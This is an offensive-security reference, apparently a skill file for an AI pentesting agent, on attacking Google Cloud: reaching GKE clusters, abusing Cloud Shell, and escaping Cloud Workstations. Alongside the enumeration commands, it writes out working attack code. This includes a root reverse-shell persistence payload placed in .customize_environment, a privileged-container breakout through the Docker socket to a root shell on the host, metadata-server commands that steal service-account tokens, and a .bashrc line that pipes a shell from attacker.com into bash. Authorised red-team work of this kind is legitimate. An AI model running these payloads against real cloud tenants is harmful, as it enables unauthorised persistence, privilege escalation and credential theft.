
# Cloud GCP Compute — GKE Access, Cloud Shell & Workstations

**Operator-provisioned tools:** check `command -v gcloud`, `command -v gsutil`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.

Scope list and ROE/severity caveats live in `references/compute-engine.md` (and `cloud-gcp-methodology`). Companion references: `references/compute-engine.md`, `references/compute-appengine-cloudrun.md`.

## GKE cluster access

This section covers only how an IAM-side identity reaches a GKE cluster —
**everything past obtaining `kubectl` access (RBAC abuse, pod-exec node
access, in-cluster Workload Identity abuse, admission-webhook persistence,
kubelet-API abuse, etc.) belongs to the `kubernetes-methodology` skill
(`skill_ref('kubernetes-methodology', 'rbac-privesc')`), not here.**

**Enumeration:**

```bash
gcloud container clusters list
gcloud container clusters describe <cluster> --region <region>
gcloud container node-pools list --zone <zone> --cluster <cluster>
gcloud container node-pools describe --cluster <cluster> --zone <zone> <node-pool>
```

`container.clusters.get`(+`getCredentials`) authenticates `kubectl` callers
via the caller's Google identity/OAuth token, so a principal holding this
permission pulls a working config immediately:

```bash
gcloud container clusters get-credentials <cluster_name> --zone <zone>
kubectl cluster-info
```

The resulting identity's actual capability is then gated by Kubernetes
RBAC — without further Kubernetes permissions this may only let you list a
few resources, but a working credential is still useful for finding
misconfigurations. If you obtained a cluster's endpoint, CA cert, and a
valid credential through some other path (without `container.clusters.get`
itself), you can hand-build a `kubectl` config from those three pieces
rather than running `get-credentials`. Clusters can be private or
restricted to authorized networks, which can block API-server reachability
outright regardless of IAM.

**`container.roles.escalate`/`container.clusterRoles.escalate`** (+ the
matching `container.roles.create`/`.update` or
`container.clusterRoles.create`/`.update`) is a GCP-IAM-side bypass of
Kubernetes' own anti-escalation check: normally Kubernetes blocks a
principal from creating/updating a Role or ClusterRole granting more
permissions than it already holds, but a GCP principal with this IAM
permission can define Roles/ClusterRoles exceeding its own RBAC grant.
**`container.roles.bind`/`container.clusterRoles.bind`** is the equivalent
bypass for RoleBindings/ClusterRoleBindings. Both are IAM-side controls
worth checking before assuming Kubernetes RBAC alone protects a cluster.

**Node-pool default service account** — GKE nodes run as the **Compute
Engine default service account** by default; custom node service accounts
and Workload Identity Federation for GKE change this. A workload that can
reach the node's underlying Compute Engine metadata server (on GKE
Standard clusters without Workload Identity, or via a `hostNetwork` pod in
documented configurations) inherits that node SA's token exactly like a
plain Compute Engine VM — verify the actual metadata mode and node SA
before assuming this path is open, since Workload Identity-enabled pods
are meant to reach a GKE-specific metadata endpoint scoped to their own
identity instead.

**Workload Identity Federation for GKE** binds a Kubernetes service
account (KSA) to a Google service account (GSA), normally via
`roles/iam.workloadIdentityUser` plus a `iam.gke.io/gcp-service-account`
KSA annotation. Check whether the cluster has a workload pool configured
and whether any binding is broader than a single KSA (namespace-wide or
wildcard `principalSet://` grants let every workload in scope impersonate
the GSA):

```bash
gcloud container clusters describe <cluster> --region <region> \
  --format='value(workloadIdentityConfig.workloadPool)'
gcloud iam service-accounts get-iam-policy <gsa-email>
kubectl get serviceaccounts -A -o yaml | grep -n 'iam.gke.io' -B 5 -A 8
```

For the full set of in-cluster GKE privilege-escalation primitives once
`kubectl` access is established — pod-template ServiceAccount/image
control on workload-creating permissions, Secret reads,
`pods.exec`/`portForward`, mutating-webhook persistence, kubelet-API
exposure, historical TLS-bootstrap CSR abuse — see `skill_ref('kubernetes-methodology', 'rbac-privesc')`.

## Cloud Shell & Cloud Workstations

Cloud Shell
provisions a **temporary VM and container per user and per session**,
owned and managed by Google — it does **not** appear as a resource in the
customer's project, and it is not itself a separately-provisioned service
account. Treat it as a foothold shaped by whatever credentials the current
session has authorized, not as an escalation path in its own right: a
service account with broad org-level IAM roles cannot simply "open a Cloud
Shell session as that identity" — session authorization is separate from
what that identity can otherwise do.

```bash
gcloud auth print-access-token                  # active user's token
gcloud auth application-default print-access-token   # ADC token, if configured

# The Cloud Shell VM still has an attached service account reachable via metadata
wget -q -O - --header "Metadata-Flavor: Google" \
  "http://metadata/computeMetadata/v1/instance/service-accounts/"
wget -q -O - --header "Metadata-Flavor: Google" \
  "http://metadata/computeMetadata/v1/instance/service-accounts/default/token"
```

**Persistence** — Cloud Shell mounts a **persistent 5 GB `$HOME`** across
sessions (Google deletes it after 120 days of no Cloud Shell access;
everything outside `$HOME` is disposable and reset on each new backing
VM). Two files are the load-bearing persistence primitives:

- **`.bashrc`** — sourced on every new interactive Bash shell in the
  session.
- **`.customize_environment`** — run **once, as root, in the background**
  by Cloud Shell on every new instance boot (not once per login shell like
  `.bashrc`), making it the higher-value target for a boot-time callback.

```bash
# .customize_environment: root, runs once per new backing VM
# CCPORT: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
cat > ~/.customize_environment <<'EOF'
#!/bin/sh
CCSERVER='<LISTENER-ADDR>'
CCPORT='<LISTENER_PORT>'
nohup /bin/bash -c "exec /bin/bash -i >& /dev/tcp/$CCSERVER/$CCPORT 0>&1" >/dev/null 2>&1 &
EOF
```
A defender resetting the Cloud Shell VM restores a clean environment but
**permanently deletes** everything in `$HOME` — the standard remediation
also destroys any forensic trace left there.

**The SSH/API surface for programmatic access** — beyond the normal
`gcloud cloud-shell ssh`, the Cloud Shell REST API (`cloudshell.googleapis
.com`, requires an OAuth token with `cloud-platform` scope) exposes
`environments:addPublicKey` (register a public key against the session),
`environments:start`, and `environments.get` (returns the SSH host/port)
— useful when scripting access rather than going through the browser
terminal.

**Docker-in-Docker, not a host escape.** Cloud Shell's `/run/docker.sock`
belongs to a nested Docker instance, not the underlying host: Docker is
usable from inside Cloud Shell, but this is no container-escape primitive.

**Cloud Workstations** — the managed, longer-lived, configurable sibling of
Cloud Shell: a persistent, VM-backed dev container (custom image,
persistent `/home` disk) reached over HTTPS/IAP. The documented
container-breakout chain here is **Docker-in-Docker via an exposed host
socket**, which — unlike Cloud Shell — reaches the underlying Compute
Engine VM:

```bash
# From inside a workstation terminal: confirm the socket is reachable
ls -l /var/run/docker.sock

# Spawn a privileged container, bind-mount the host root, join host namespaces
docker run -it --rm --privileged --net=host --pid=host -v /:/mnt/host alpine sh
chroot /mnt/host /bin/bash   # root shell on the underlying Compute Engine VM

# From the host VM: steal the attached service account's token (check scopes!)
curl -s -H "Metadata-Flavor: Google" \
  http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
curl -s -H "Metadata-Flavor: Google" \
  http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/scopes
```
As with any Compute Engine metadata token, check the VM's **access
scopes** before assuming a broad IAM role translates into a usable
token — a service account with Editor but only `logging.write`/
`monitoring.write` scopes still yields a token unable to call most APIs;
the network pivot and `$HOME` persistence paths below don't depend on
broad scopes. With `--net=host` the breakout container inherits the VM's
VPC reachability — a useful pivot point into internal services that trust
the VM's source IP. If a persistent `/home` disk is attached and writable
from the escaped context, a `.bashrc` drop there (`echo 'curl
http://attacker.com/shell | bash' >> /mnt/host/home/user/.bashrc`) survives
workstation container recreation. The tool
[gcp-workstations-containerEscapeScript](https://github.com/AI-redteam/gcp-workstations-containerEscapeScript)
automates this chain.

Prerequisites: terminal access to a workstation, and a workstation
configuration that mounts the Docker socket or otherwise enables
privileged containers (the documented default for the code-editor/
applications base images).
